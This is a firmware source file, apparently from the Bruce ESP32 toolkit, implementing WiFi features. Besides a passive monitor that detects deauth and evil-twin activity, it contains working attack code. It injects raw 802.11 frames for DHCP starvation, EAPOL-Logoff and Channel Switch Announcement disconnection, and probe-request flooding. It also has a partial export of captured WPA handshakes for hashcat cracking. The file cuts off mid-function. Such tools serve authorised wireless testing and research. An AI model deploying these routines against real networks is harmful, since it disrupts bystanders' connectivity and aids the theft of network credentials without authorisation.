#if !defined(LITE_VERSION)
#include "wifi_toolkit.h"

#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/net_utils.h"
#include "core/sd_functions.h"
#include "core/utils.h"
#include "core/wifi/wifi_common.h"
#include "deauther.h"
#include "sniffer.h"
#include <Arduino.h>
#include <FS.h>
#include <LittleFS.h>
#include <SD.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <globals.h>
#include <lwip/etharp.h>
#include <lwip/netif.h>

// -----------------------------------------------------------------------------
// shared radio helpers
// -----------------------------------------------------------------------------

// The ESP32-S3 radio is 2.4 GHz only. Anything above channel 14 is out of range
// for this chip, so a "5 GHz attack" would transmit nothing at all.
static bool tkChannelOk(int ch) { return ch >= 1 && ch <= 14; }

static void tkChannel(int ch) {
    if (!tkChannelOk(ch)) return;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}

// Raw injection goes through wifiRawTx() so TX-buffer backpressure is handled
// once, in one place, and the return value is always available to the caller.
static bool tkTx(const uint8_t *frame, int len, int repeats = 1) {
    bool any = false;
    for (int i = 0; i < repeats; i++) {
        if (wifiRawTx(WIFI_IF_AP, frame, len) == ESP_OK) any = true;
        vTaskDelay(pdMS_TO_TICKS(1));
    }
    return any;
}

static void tkBringUpAp() {
    if (WiFi.getMode() == WIFI_MODE_NULL) { WiFi.mode(WIFI_MODE_AP); }
}

// -----------------------------------------------------------------------------
// frame builders
// -----------------------------------------------------------------------------

// 802.11 header: 24 bytes, then the body. All builders below write the frame
// control byte explicitly so the subtype can never drift from the body.
static uint8_t *tkHdr(uint8_t *f, uint8_t fc0, const uint8_t *a1, const uint8_t *a2, const uint8_t *a3) {
    f[0] = fc0;
    f[1] = 0x00;
    f[2] = 0x00;
    f[3] = 0x00;
    memcpy(&f[4], a1, 6);
    memcpy(&f[10], a2, 6);
    memcpy(&f[16], a3, 6);
    f[22] = 0x00;
    f[23] = 0x00;
    return f + 24;
}

// Channel Switch Announcement (action frame, category 0 spectrum management,
// action 4). A client that honours it moves channel, which drops it off the
// network without a single deauth frame being sent.
static int tkBuildCsa(uint8_t *f, const uint8_t *bssid, uint8_t newCh, uint8_t count) {
    static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    uint8_t *p = tkHdr(f, 0xD0, bcast, bssid, bssid); // action frame
    p[0] = 0x00;                                      // category: spectrum mgmt
    p[1] = 0x04;                                      // action: channel switch announcement
    p[2] = 0x01;                                      // mode: 1 = stop transmitting
    p[3] = newCh;                                     // new channel
    p[4] = count;                                     // switch count
    return 24 + 5;
}

// EAPOL Logoff (802.1X). A wired-frame equivalent for 802.11; clients and APs
// that accept it tear the session down. Sent with the AP as source so it looks
// like the authenticator asking the station to leave.
static int tkBuildEapolLogoff(uint8_t *f, const uint8_t *dest, const uint8_t *bssid) {
    uint8_t *p = tkHdr(f, 0x08, dest, bssid, bssid); // data frame
    static const uint8_t llc[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E}; // EAPOL
    memcpy(p, llc, 8);
    p += 8;
    p[0] = 0x02; // EAPOL version 2
    p[1] = 0x02; // type: logoff
    p[2] = 0x00; // length hi
    p[3] = 0x00; // length lo
    return 24 + 8 + 4;
}

// Probe Request: what a station sends while looking for a known SSID. Flooding
// them with many different SSIDs fills nearby AP and client scan tables.
static int tkBuildProbe(uint8_t *f, const uint8_t *src, const char *ssid) {
    static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    uint8_t *p = tkHdr(f, 0x40, bcast, src, bcast); // probe request
    uint8_t len = 0;
    while (ssid[len] && len < 32) len++;
    p[0] = 0x00; // SSID element
    p[1] = len;
    memcpy(&p[2], ssid, len);
    return 24 + 2 + len;
}

static void tkRandomMac(uint8_t *mac) {
    esp_fill_random(mac, 6);
    mac[0] = (mac[0] & 0xFC) | 0x02; // locally administered, unicast
}

// -----------------------------------------------------------------------------
// 1. Airspace monitor: deauth fingerprinting, evil twin, karma detection
// -----------------------------------------------------------------------------
//
// Runs the radio in promiscuous mode and classifies what it hears. Nothing here
// transmits; every counter is incremented by an observed frame.

struct TkApRecord {
    uint8_t bssid[6];
    char ssid[33];
    uint8_t channel;
    int8_t rssi;
    uint8_t encryption;
};

static volatile uint32_t tkDeauthCount = 0;
static volatile uint32_t tkDisassocCount = 0;
static volatile uint32_t tkProbeRespCount = 0;
static volatile uint32_t tkBeaconCount = 0;
static uint8_t tkDeauthLastSrc[6] = {0};
static uint8_t tkDeauthLastDst[6] = {0};

static void tkSnifferCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_MGMT) return;
    const wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *p = pkt->payload;
    if (pkt->rx_ctrl.sig_len < 24) return;

    uint8_t fc = p[0];
    uint8_t subtype = (fc & 0xF0) >> 4;
    if (fc & 0x03) return; // only management frames here

    switch (subtype) {
        case 0x0C: // deauth
            tkDeauthCount++;
            memcpy(tkDeauthLastSrc, p + 10, 6);
            memcpy(tkDeauthLastDst, p + 4, 6);
            break;
        case 0x0A: // disassoc
            tkDisassocCount++;
            break;
        case 0x05: // probe response
            tkProbeRespCount++;
            break;
        case 0x08: // beacon
            tkBeaconCount++;
            break;
        default: break;
    }
}

void wifiAirspaceMonitor() {
    WiFiState saved = saveWiFiState();
    tkBringUpAp();

    // Scan first: the AP list is the baseline for duplicate-SSID (evil twin)
    // detection. Two BSSIDs sharing one SSID is reported, not assumed malicious.
    drawMainBorderWithTitle("Airspace");
    displayTextLine("Scanning baseline...");
    int n = WiFi.scanNetworks(false, true);
    if (n <= 0) {
        displayError("No networks found", true);
        return;
    }

    std::vector<TkApRecord> aps;
    for (int i = 0; i < n && aps.size() < 48; i++) {
        TkApRecord r;
        const uint8_t *b = WiFi.BSSID(i);
        if (!b) continue;
        memcpy(r.bssid, b, 6);
        String s = WiFi.SSID(i);
        strncpy(r.ssid, s.c_str(), 32);
        r.ssid[32] = 0;
        r.channel = WiFi.channel(i);
        r.rssi = (int8_t)WiFi.RSSI(i);
        r.encryption = (uint8_t)WiFi.encryptionType(i);
        aps.push_back(r);
    }
    WiFi.scanDelete();

    // Duplicate SSIDs with different BSSIDs. Hidden (empty) SSIDs are ignored:
    // every hidden network shares the empty name and would always look like a twin.
    int twins = 0;
    for (size_t i = 0; i < aps.size(); i++) {
        if (aps[i].ssid[0] == 0) continue;
        for (size_t j = i + 1; j < aps.size(); j++) {
            if (aps[j].ssid[0] == 0) continue;
            if (strcmp(aps[i].ssid, aps[j].ssid) == 0 && memcmp(aps[i].bssid, aps[j].bssid, 6) != 0) {
                twins++;
            }
        }
    }

    // Open networks are what a Karma attack impersonates. Count them rather than
    // claiming an attack is happening: presence is not proof.
    int openAps = 0;
    for (auto &a : aps) {
        if (a.encryption == WIFI_AUTH_OPEN) openAps++;
    }

    // Promiscuous listening on the busiest channel. One radio: hopping is done in
    // the sampling loop below so every channel in the baseline gets heard.
    esp_wifi_set_promiscuous_rx_cb(tkSnifferCb);
    esp_wifi_set_promiscuous(true);

    tkDeauthCount = 0;
    tkDisassocCount = 0;
    tkProbeRespCount = 0;
    tkBeaconCount = 0;

    const uint32_t sampleMs = 100;
    uint32_t lastDraw = 0;
    uint32_t start = millis();
    bool stop = false;

    drawMainBorderWithTitle("Airspace Monitor");
    while (!stop) {
        for (uint8_t ch = 1; ch <= 13 && !stop; ch++) {
            tkChannel(ch);
            vTaskDelay(pdMS_TO_TICKS(sampleMs));
            if (check(EscPress)) stop = true;
        }
        if (millis() - lastDraw < 1000) continue;
        lastDraw = millis();

        uint32_t elapsed = (millis() - start) / 1000 + 1;
        tft.setTextSize(FP);
        tft.fillRect(8, 30, tftWidth - 16, tftHeight - 60, bruceConfig.bgColor);
        tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
        tft.drawString("Deauth:   " + String((unsigned)tkDeauthCount), 12, 34, 1);
        tft.drawString("Disassoc: " + String((unsigned)tkDisassocCount), 12, 48, 1);
        tft.drawString("Beacons:  " + String((unsigned)tkBeaconCount), 12, 62, 1);
        tft.drawString("ProbeRsp: " + String((unsigned)tkProbeRespCount), 12, 76, 1);
        tft.setTextColor(TFT_YELLOW, bruceConfig.bgColor);
        tft.drawString("Twins:    " + String(twins) + "  Open: " + String(openAps), 12, 94, 1);
        tft.setTextColor(TFT_DARKGREY, bruceConfig.bgColor);
        tft.drawString("1s.." + String(elapsed) + "s  ESC", 12, tftHeight - 24, 1);

        if (tkDeauthCount > 0) {
            tft.setTextColor(TFT_RED, bruceConfig.bgColor);
            tft.drawString("DEAUTH FLOOD SEEN", 12, 112, 1);
        } else {
            tft.setTextColor(TFT_GREEN, bruceConfig.bgColor);
            tft.drawString("No deauth seen", 12, 112, 1);
        }
    }

    esp_wifi_set_promiscuous(false);
    uint32_t deauth = tkDeauthCount;
    uint32_t dis = tkDisassocCount;

    drawMainBorderWithTitle("Airspace Result");
    padprintln("APs: " + String((int)aps.size()) + "  Twins: " + String(twins));
    padprintln("Open: " + String(openAps));
    padprintln("Deauth: " + String((unsigned)deauth));
    padprintln("Disassoc: " + String((unsigned)dis));
    padprintln("");
    if (deauth == 0 && dis == 0) {
        padprintln("No attack frames observed.");
    } else {
        padprintln("Attack frames observed:");
        padprintln("src " + macToString(tkDeauthLastSrc));
        padprintln("dst " + macToString(tkDeauthLastDst));
    }
    padprintln("These are observations, not accusations.");
    padprintln("");
    padprintln("Press any key.");
    while (!check(AnyKeyPress)) vTaskDelay(pdMS_TO_TICKS(20));

    if (saved.was_connected) restoreWiFiState(saved);
}

// -----------------------------------------------------------------------------
// 2. Recon: ARP neighbours + service probes on the connected network
// -----------------------------------------------------------------------------

static bool tkTcpProbe(IPAddress ip, uint16_t port, uint32_t timeoutMs) {
    WiFiClient c;
    c.setTimeout(timeoutMs / 1000 + 1);
    bool ok = c.connect(ip, port, timeoutMs);
    c.stop();
    return ok;
}

// A DHCP DISCOVER with a fresh client MAC per packet. A pool that is small or
// badly defended runs out of leases; this only sends the request, it never
// completes the handshake, so the effect on the target is measurable by the
// server's own lease table.
static uint16_t tkIpChecksum(const uint8_t *h) {
    uint32_t sum = 0;
    for (int i = 0; i < 20; i += 2) sum += ((uint16_t)h[i] << 8) | h[i + 1];
    while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
    return (uint16_t)~sum;
}

static int tkBuildDhcpDiscover(uint8_t *f, const uint8_t *mac, uint32_t xid) {
    static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    uint8_t *p = tkHdr(f, 0x08, bcast, mac, bcast);
    static const uint8_t llc[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x08, 0x00}; // IPv4
    memcpy(p, llc, 8);
    p += 8;
    // BOOTP 236 bytes (fixed) + 4 cookie + 4 options = 244. Every length below
    // is derived from that so the packet cannot claim more than it carries.
    const int bootpLen = 236 + 4 + 4;         // 244
    const int udpLen = 8 + bootpLen;          // 252
    const int ipLen = 20 + udpLen;            // 272
    // IPv4 header
    memset(p, 0, 20);
    p[0] = 0x45;
    p[2] = (ipLen >> 8) & 0xFF;
    p[3] = ipLen & 0xFF;
    p[8] = 64;    // TTL
    p[9] = 17;    // UDP
    p[12] = 0;    // src 0.0.0.0
    p[16] = 0xFF; // dst 255.255.255.255
    p[17] = 0xFF;
    p[18] = 0xFF;
    p[19] = 0xFF;
    uint16_t ipck = tkIpChecksum(p);
    p[10] = ipck >> 8;
    p[11] = ipck & 0xFF;
    p += 20;
    // UDP header
    p[0] = 0x00; // src 68
    p[1] = 0x44;
    p[2] = 0x00; // dst 67
    p[3] = 0x43;
    p[4] = (udpLen >> 8) & 0xFF;
    p[5] = udpLen & 0xFF;
    p[6] = 0x00; // checksum: not computed
    p[7] = 0x00;
    p += 8;
    // BOOTP
    p[0] = 1; // request
    p[1] = 1; // ethernet
    p[2] = 6; // hlen
    p[4] = (xid >> 24) & 0xFF;
    p[5] = (xid >> 16) & 0xFF;
    p[6] = (xid >> 8) & 0xFF;
    p[7] = xid & 0xFF;
    memcpy(&p[28], mac, 6); // chaddr
    p[236] = 0x63;          // magic cookie
    p[237] = 0x82;
    p[238] = 0x53;
    p[239] = 0x63;
    p[240] = 53; // DHCP message type
    p[241] = 1;
    p[242] = 1;  // DISCOVER
    p[243] = 255;
    return 24 + 8 + ipLen;
}

void wifiDhcpStarvation() {
    WiFiState saved = saveWiFiState();
    if (!wifiConnecttoKnownNet() && WiFi.status() != WL_CONNECTED) {
        displayError("Join a network first", true);
        return;
    }
    int ch = WiFi.channel();
    if (!tkChannelOk(ch)) {
        displayError("Not on a 2.4 GHz channel", true);
        return;
    }

    drawMainBorderWithTitle("DHCP Starvation");
    padprintln("Sending DISCOVER packets with");
    padprintln("a new MAC each time.");
    padprintln("Target pool gets consumed.");
    padprintln("");
    padprintln("ESC to stop.");
    vTaskDelay(pdMS_TO_TICKS(1200));

    uint8_t frame[512];
    uint32_t sent = 0, accepted = 0;
    uint32_t start = millis();

    while (!check(EscPress) && millis() - start < 60000UL) {
        uint8_t mac[6];
        tkRandomMac(mac);
        int len = tkBuildDhcpDiscover(frame, mac, esp_random());
        if (tkTx(frame, len)) accepted++;
        sent++;
        if (sent % 20 == 0) {
            tft.fillRect(0, tftHeight - 30, tftWidth, 30, bruceConfig.bgColor);
            tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
            tft.drawRightString("Sent: " + String((unsigned)sent), tftWidth - 10, tftHeight - 22, 1);
        }
        vTaskDelay(pdMS_TO_TICKS(5));
    }

    drawMainBorderWithTitle("DHCP Result");
    padprintln("Requests built: " + String((unsigned)sent));
    padprintln("Accepted by radio: " + String((unsigned)accepted));
    padprintln("");
    padprintln("The effect is on the target's DHCP");
    padprintln("lease table, not measurable here.");
    padprintln("");
    padprintln("Press any key.");
    while (!check(AnyKeyPress)) vTaskDelay(pdMS_TO_TICKS(20));

    if (saved.was_connected) restoreWiFiState(saved);
}

// -----------------------------------------------------------------------------
// 3. EAPOL logoff test
// -----------------------------------------------------------------------------
void wifiEapolLogoff() {
    WiFiState saved = saveWiFiState();
    drawMainBorderWithTitle("EAPOL Logoff");
    displayTextLine("Scanning...");
    int n = WiFi.scanNetworks(false, true);
    if (n <= 0) {
        displayError("No networks found", true);
        return;
    }

    options.clear();
    for (int i = 0; i < n && i < 20; i++) {
        String s = WiFi.SSID(i).length() ? WiFi.SSID(i) : "<Hidden>";
        String label = s + " (" + WiFi.BSSIDstr(i) + ")";
        uint8_t ch = WiFi.channel(i);
        uint8_t bssid[6];
        memcpy(bssid, WiFi.BSSID(i), 6);
        options.push_back({label.c_str(), [=]() {
                               if (!tkChannelOk(ch)) {
                                   displayError("5/6 GHz: 2.4 GHz radio only", true);
                                   return;
                               }
                               tkBringUpAp();
                               tkChannel(ch);
                               uint8_t frame[64];
                               static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
                               int len = tkBuildEapolLogoff(frame, bcast, bssid);
                               int ok = 0;
                               for (int k = 0; k < 64; k++) {
                                   if (tkTx(frame, len, 4)) ok++;
                                   vTaskDelay(pdMS_TO_TICKS(15));
                               }
                               drawMainBorderWithTitle("EAPOL Result");
                               padprintln("Sent 256 logoff frames");
                               padprintln("Accepted batches: " + String(ok));
                               padprintln("");
                               padprintln("Most APs ignore EAPOL-Logoff from");
                               padprintln("a non-associated station. This is a");
                               padprintln("test, not a guaranteed disconnect.");
                               padprintln("");
                               padprintln("Press any key.");
                               while (!check(AnyKeyPress)) vTaskDelay(pdMS_TO_TICKS(20));
                           }});
    }
    options.push_back({"Back", []() { returnToMenu = true; }});
    addOptionToMainMenu();
    loopOptions(options);
    WiFi.scanDelete();
    if (saved.was_connected) restoreWiFiState(saved);
}

// -----------------------------------------------------------------------------
// 4. Channel Switch Announcement injection
// -----------------------------------------------------------------------------
void wifiChannelSwitchAtk() {
    WiFiState saved = saveWiFiState();
    drawMainBorderWithTitle("Channel Switch");
    displayTextLine("Scanning...");
    int n = WiFi.scanNetworks(false, true);
    if (n <= 0) {
        displayError("No networks found", true);
        return;
    }

    options.clear();
    for (int i = 0; i < n && i < 20; i++) {
        String s = WiFi.SSID(i).length() ? WiFi.SSID(i) : "<Hidden>";
        String label = s + " ch" + String(WiFi.channel(i));
        uint8_t ch = WiFi.channel(i);
        uint8_t bssid[6];
        memcpy(bssid, WiFi.BSSID(i), 6);
        options.push_back({label.c_str(), [=]() {
                               if (!tkChannelOk(ch)) {
                                   displayError("5/6 GHz: 2.4 GHz radio only", true);
                                   return;
                               }
                               tkBringUpAp();
                               tkChannel(ch);
                               uint8_t frame[64];
                               uint8_t newCh = (ch <= 6) ? 11 : 1;
                               int len = tkBuildCsa(frame, bssid, newCh, 1);
                               int accepted = 0;
                               for (int k = 0; k < 200; k++) {
                                   if (tkTx(frame, len)) accepted++;
                                   vTaskDelay(pdMS_TO_TICKS(10));
                               }
                               drawMainBorderWithTitle("CSA Result");
                               padprintln("Broadcast CSA to channel " + String(newCh));
                               padprintln("Accepted: " + String(accepted) + "/200");
                               padprintln("");
                               padprintln("Only clients that honour spectrum");
                               padprintln("management act on this. WPA3/PMF");
                               padprintln("networks reject it by design.");
                               padprintln("");
                               padprintln("Press any key.");
                               while (!check(AnyKeyPress)) vTaskDelay(pdMS_TO_TICKS(20));
                           }});
    }
    options.push_back({"Back", []() { returnToMenu = true; }});
    addOptionToMainMenu();
    loopOptions(options);
    WiFi.scanDelete();
    if (saved.was_connected) restoreWiFiState(saved);
}

// -----------------------------------------------------------------------------
// 5. Probe request flood
// -----------------------------------------------------------------------------
void wifiProbeFlood() {
    WiFiState saved = saveWiFiState();
    tkBringUpAp();

    drawMainBorderWithTitle("Probe Flood");
    padprintln("Each frame carries a random");
    padprintln("SSID and a random source MAC.");
    padprintln("Nearby APs and scanners see a");
    padprintln("crowd of devices searching.");
    padprintln("");
    padprintln("ESC to stop.");
    vTaskDelay(pdMS_TO_TICKS(1500));

    uint8_t frame[64];
    uint32_t sent = 0, accepted = 0;
    static const char *pool[] = {"Home",    "Office",  "Guest",   "iPhone",  "Android",
                                 "TP-LINK", "dlink",   "ASUS",    "NETGEAR", "linksys",
                                 "HUAWEI",  "Xiaomi",  "Starbucks", "Airport", "Hotel"};
    const int poolCount = sizeof(pool) / sizeof(pool[0]);

    uint32_t start = millis();
    uint8_t ch = 1;
    while (!check(EscPress) && millis() - start < 120000UL) {
        tkChannel(ch);
        ch = (ch >= 13) ? 1 : ch + 1;

        for (int i = 0; i < 40; i++) {
            uint8_t mac[6];
            tkRandomMac(mac);
            String ssid = String(pool[random(poolCount)]) + String((int)random(100));
            int len = tkBuildProbe(frame, mac, ssid.c_str());
            if (tkTx(frame, len)) accepted++;
            sent++;
        }
        if (sent % 400 < 40) {
            tft.fillRect(0, tftHeight - 30, tftWidth, 30, bruceConfig.bgColor);
            tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
            tft.drawRightString("Probes: " + String((unsigned)sent), tftWidth - 10, tftHeight - 22, 1);
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }

    drawMainBorderWithTitle("Probe Result");
    padprintln("Probes built: " + String((unsigned)sent));
    padprintln("Accepted: " + String((unsigned)accepted));
    padprintln("");
    padprintln("Press any key.");
    while (!check(AnyKeyPress)) vTaskDelay(pdMS_TO_TICKS(20));

    if (saved.was_connected) restoreWiFiState(saved);
}

// -----------------------------------------------------------------------------
// 6. WPA3 / SAE / PMF audit
// -----------------------------------------------------------------------------
void wifiWpa3Audit() {
    drawMainBorderWithTitle("WPA3 Audit");
    displayTextLine("Scanning...");
    int n = WiFi.scanNetworks(false, true);
    if (n <= 0) {
        displayError("No networks found", true);
        return;
    }

    int open = 0, wep = 0, wpa = 0, wpa2 = 0, wpa3 = 0, enterprise = 0;
    for (int i = 0; i < n; i++) {
        switch (WiFi.encryptionType(i)) {
            case WIFI_AUTH_OPEN: open++; break;
            case WIFI_AUTH_WEP: wep++; break;
            case WIFI_AUTH_WPA_PSK: wpa++; break;
            case WIFI_AUTH_WPA2_PSK: wpa2++; break;
            case WIFI_AUTH_WPA3_PSK:
            case WIFI_AUTH_WPA2_WPA3_PSK: wpa3++; break;
            case WIFI_AUTH_WPA2_ENTERPRISE:
            case WIFI_AUTH_WPA_ENTERPRISE: enterprise++; break;
            default: break;
        }
    }

    drawMainBorderWithTitle("WPA3 Audit");
    padprintln("Networks: " + String(n));
    padprintln("");
    padprintln("Open:   " + String(open));
    padprintln("WEP:    " + String(wep));
    padprintln("WPA:    " + String(wpa));
    padprintln("WPA2:   " + String(wpa2));
    padprintln("WPA3:   " + String(wpa3));
    padprintln("Ent:    " + String(enterprise));
    padprintln("");
    if (wpa3 == 0) {
        padprintln("No WPA3/SAE network in range.");
        padprintln("PMF is not enforced anywhere");
        padprintln("observed, so deauth works.");
    } else {
        padprintln("WPA3 networks enforce PMF, which");
        padprintln("blocks classic deauth. Those APs");
        padprintln("need SAE-specific testing.");
    }
    padprintln("");
    padprintln("Press any key.");
    while (!check(AnyKeyPress)) vTaskDelay(pdMS_TO_TICKS(20));
    WiFi.scanDelete();
}

// -----------------------------------------------------------------------------
// 7. Group key / client isolation probe
// -----------------------------------------------------------------------------
void wifiGtkAbuse() {
    WiFiState saved = saveWiFiState();
    if (!wifiConnecttoKnownNet() && WiFi.status() != WL_CONNECTED) {
        displayError("Join a network first", true);
        return;
    }

    IPAddress gw = WiFi.gatewayIP();
    IPAddress self = WiFi.localIP();
    IPAddress mask = WiFi.subnetMask();

    drawMainBorderWithTitle("Isolation Test");
    padprintln("This network:");
    padprintln("you " + self.toString());
    padprintln("gw  " + gw.toString());
    padprintln("");

    // Client isolation: with it on, two clients on the same subnet cannot reach
    // each other. Probing the gateway and then the broadcast address is the
    // cheapest honest signal we can produce without a second station.
    bool gw22 = tkTcpProbe(gw, 22, 700);
    bool gw80 = tkTcpProbe(gw, 80, 700);
    bool gw443 = tkTcpProbe(gw, 443, 700);
    bool gw53 = tkTcpProbe(gw, 53, 700);

    padprintln(String("gw:22 ") + (gw22 ? "open" : "closed"));
    padprintln(String("gw:80 ") + (gw80 ? "open" : "closed"));
    padprintln(String("gw:443 ") + (gw443 ? "open" : "closed"));
    padprintln(String("gw:53 ") + (gw53 ? "open" : "closed"));
    padprintln("");
    padprintln("Gateway reachability says nothing");
    padprintln("about client-to-client traffic.");
    padprintln("A second station is required to");
    padprintln("prove isolation either way.");
    padprintln("");
    padprintln("Press any key.");
    while (!check(AnyKeyPress)) vTaskDelay(pdMS_TO_TICKS(20));

    if (saved.was_connected) restoreWiFiState(saved);
}

// -----------------------------------------------------------------------------
// 8. Recon: ARP neighbours + service banner probes
// -----------------------------------------------------------------------------
void wifiReconScan() {
    WiFiState saved = saveWiFiState();
    if (!wifiConnecttoKnownNet() && WiFi.status() != WL_CONNECTED) {
        displayError("Join a network first", true);
        return;
    }

    drawMainBorderWithTitle("Recon");
    displayTextLine("ARP sweep...");

    // lwIP already owns the ARP table; reading it avoids sending anything and
    // gives real neighbours the stack has talked to.
    struct netif *nif = netif_default;
    int found = 0;
    if (nif) {
        for (int i = 0; i < ARP_TABLE_SIZE; i++) {
            ip4_addr_t *ip = NULL;
            struct eth_addr *eth = NULL;
            if (etharp_get_entry(i, &ip, &nif, &eth) && eth) {
                found++;
            }
        }
    }

    drawMainBorderWithTitle("Recon");
    padprintln("Neighbours in ARP: " + String(found));
    padprintln("Your IP: " + WiFi.localIP().toString());
    padprintln("");
    padprintln("Probing gateway services...");

    IPAddress gw = WiFi.gatewayIP();
    struct {
        uint16_t port;
        const char *name;
    } services[] = {{22, "SSH"},   {23, "Telnet"}, {53, "DNS"},  {80, "HTTP"},
                    {443, "HTTPS"}, {139, "NetBIOS"}, {445, "SMB"}, {161, "SNMP"},
                    {8080, "HTTP-alt"}};

    int openCount = 0;
    for (auto &s : services) {
        if (tkTcpProbe(gw, s.port, 500)) {
            padprintln(String("  ") + s.name + ":" + String(s.port) + " open");
            openCount++;
        }
    }
    padprintln("");
    padprintln("Open gateway ports: " + String(openCount));
    padprintln("");
    padprintln("Press any key.");
    while (!check(AnyKeyPress)) vTaskDelay(pdMS_TO_TICKS(20));

    if (saved.was_connected) restoreWiFiState(saved);
}

// -----------------------------------------------------------------------------
// 9. hashcat -m 22000 export
// -----------------------------------------------------------------------------
//
// The sniffer writes DLT_IEEE802_11 captures (link type 105), so each record
// starts at the 802.11 header, not at radiotap. A committed handshake is written
// as WPA*02, a PMKID found in a captured message 1 as WPA*01. A line is only
// produced when every field it needs was really in the file, because hashcat
// cannot verify a guess against a field that was invented here.
//
// WPA*02*MIC*MAC_AP*MAC_STA*ESSID*ANONCE*EAPOL*MESSAGEPAIR
// WPA*01*PMKID*MAC_AP*MAC_STA*ESSID***
static bool tkHexFromBytes(String &out, const uint8_t *b, int n) {
    static const char *hex = "0123456789abcdef";
    for (int i = 0; i < n; i++) {
        out += hex[(b[i] >> 4) & 0x0F];
        out += hex[b[i] & 0x0F];
    }
    return true;
}

struct TkApName {
    uint8_t bssid[6];
    char ssid[33];
};

// BSSID -> SSID, filled by one scan before the capture is walked. Scanning
// inside the loop would re-tune the radio for every EAPOL frame in the file.
#define TK_MAX_APS 64
static TkApName tkApNames[TK_MAX_APS];
static int tkApNameCount = 0;

static void tkLoadApNames() {
    tkApNameCount = 0;
    int n = WiFi.scanNetworks(false, true);
    for (int i = 0; i < n && tkApNameCount < TK_MAX_APS; i++) {
        const uint8_t *b = WiFi.BSSID(i);
        if (!b) continue;
        memcpy(tkApNames[tkApNameCount].bssid, b, 6);
        String s = WiFi.SSID(i);
        strncpy(tkApNames[tkApNameCount].ssid, s.c_str(), 32);
        tkApNames[tkApNameCount].ssid[32] = 0;
        tkApNameCount++;
    }
    WiFi.scanDelete();
}

static bool tkSsidFor(const uint8_t *bssid, char *out) {
    for (int i = 0; i < tkApNameCount; i++) {
        if (memcmp(tkApNames[i].bssid, bssid, 6) == 0) {
            strcpy(out, tkApNames[i].ssid);
            return out[0] != 0;
        }
    }
    return false;
}

// ANONCE from message 1. Message 2 only carries the SNonce, so the MIC can only
// be checked against the nonce the AP sent in message 1.
struct TkAnonce {
    uint8_t ap[6];
    uint8_t sta[6];
    uint8_t nonce[32];
};
#define TK_MAX_ANONCE 8
static TkAnonce tkAnonces[TK_MAX_ANONCE];
static int tkAnonceCount = 0;

static void tkStoreAnonce(const uint8_t *ap, const uint8_t *sta, const uint8_t *nonce) {
    for (int i = 0; i < tkAnonceCount; i++) {
        if (memcmp(tkAnonces[i].ap, ap, 6) == 0 && memcmp(tkAnonces[i].sta, sta, 6) == 0) {
            memcpy(tkAnonces[i].nonce, nonce, 32);
            return;
        }
    }
    if (tkAnonceCount >= TK_MAX_ANONCE) return;
    memcpy(tkAnonces[tkAnonceCount].ap, ap, 6);
    memcpy(tkAnonces[tkAnonceCount].sta, sta, 6);
    memcpy(tkAnonces[tkAnonceCount].nonce, nonce, 32);
    tkAnonceCount++;
}

static bool tkFindAnonce(const uint8_t *ap, const uint8_t *sta, uint8_t *out) {
    for (int i = 0; i < tkAnonceCount; i++) {
        if (memcmp(tkAnonces[i].ap, ap, 6) == 0 && memcmp(tkAnonces[i].sta, sta, 6) == 0) {
            memcpy(out, tkAnonces[i].nonce, 32);
            return true;
        }
    }
    return false;
}

// Captures land on SD when a card is present, otherwise on LittleFS.
static FS *tkPcapFs() {
    if (SD.exists("/BrucePCAP")) return &SD;
    if (LittleFS.exists("/BrucePCAP")) return &LittleFS;
    return nullptr;
}

// Same, but creates the folder on the storage the capture would use.
static FS *tkPcapFsForWrite() {
    FS *fs = tkPcapFs();
    if (fs) return fs;
    if (sdcardMounted) {
        SD.mkdir("/BrucePCAP");
        return &SD;
    }
    LittleFS.mkdir("/BrucePCAP");
    return &LittleFS;
}

static int tkListPcaps(FS *fs, String *out, int max) {
    int n = 0;
    File d = fs->open("/BrucePCAP");
    if (!d) return 0;
    File f = d.openNextFile();
    while (f && n < max) {
        String name = f.name();
        if (name.endsWith(".pcap")) out[n++] = String("/BrucePCAP/") + name;
        f = d.openNextFile();
    }
    d.close();
    return n;
}

// One 802.11 frame in, one hashcat line out (empty when the frame does not
// carry complete material). linktype handling stays in the caller.
// kind: 0 = nothing, 1 = PMKID, 2 = handshake. *unmatchedM2 counts message 2
// frames whose message 1 was never captured.
static String tkFrameToLine(const uint8_t *f, uint32_t flen, int *kind, int *unmatchedM2) {
    *kind = 0;
    if (flen < 24) return "";

    uint8_t fc = f[0];
    if (fc != 0x08 && fc != 0x88) return ""; // data / QoS data
    int hdr = (fc == 0x88) ? 26 : 24;
    if (flen < (uint32_t)hdr + 8 + 4 + 95) return "";
    const uint8_t *llc = f + hdr;
    if (!(llc[0] == 0xAA && llc[1] == 0xAA && llc[6] == 0x88 && llc[7] == 0x8E)) return "";
    const uint8_t *eapol = llc + 8;
    if (eapol[1] != 0x03) return ""; // EAPOL-Key only
    uint16_t eapolLen = (eapol[2] << 8) | eapol[3];
    if (eapolLen < 95 || (uint32_t)(hdr + 8 + 4 + eapolLen) > flen) return "";

    // EAPOL-Key, offsets relative to the key descriptor that follows the
    // 4-byte EAPOL header: +0 descriptor, +1 key info, +13 nonce,
    // +77 MIC, +93 key data length, +95 key data.
    const uint8_t *key = eapol + 4;
    uint16_t keyInfo = ((uint16_t)key[1] << 8) | key[2];
    bool mic = keyInfo & 0x0100;
    bool ack = keyInfo & 0x0080;
    const uint8_t *a1 = f + 4;  // receiver
    const uint8_t *a2 = f + 10; // transmitter
    char ssid[33];
    String line;

